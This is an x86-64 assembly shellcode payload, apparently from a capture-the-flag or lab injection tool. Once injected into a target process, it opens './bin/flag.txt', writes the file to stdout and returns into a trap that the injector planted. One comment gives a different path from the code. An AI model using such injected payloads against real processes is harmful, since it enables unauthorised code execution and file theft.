; payload_std_out_x86_64.asm — opens ./bin/flag.txt and copies it to stdout.
;
; The payload carries no int3 of its own: it ends with `ret`, and the injector
; pushes the address of a trap it planted in the target as the return address
; (via setupRemoteCall), so this `ret` lands on that trap and hands control
; back -- the same return-into-trap mechanism the shared-object (dlopen) path uses.

BITS 64
DEFAULT REL
ORG 0

_start:
    ; fd = open("/flag.txt", O_RDONLY, 0)
    mov     eax, 2
    lea     rdi, [rel flag_path]
    xor     esi, esi
    xor     edx, edx
    syscall

    test    rax, rax
    js      .exit_failure

    mov     r12, rax

    sub     rsp, 4096

.read:
    xor     eax, eax
    mov     rdi, r12
    mov     rsi, rsp
    mov     edx, 4096
    syscall

    test    rax, rax
    jle     .close

    mov     rdx, rax
    mov     rsi, rsp

.write:
    mov     eax, 1          ; SYS_write
    mov     edi, 1          ; stdout
    syscall

    test    rax, rax
    jle     .close

    add     rsi, rax
    sub     rdx, rax
    jnz     .write

    jmp     .read

.close:
    add     rsp, 4096

    mov     eax, 3
    mov     rdi, r12
    syscall

    ret                     ; return into the injector's planted trap (success)

.exit_failure:
    ret                     ; return into the injector's planted trap (failure)

flag_path:
    db "./bin/flag.txt", 0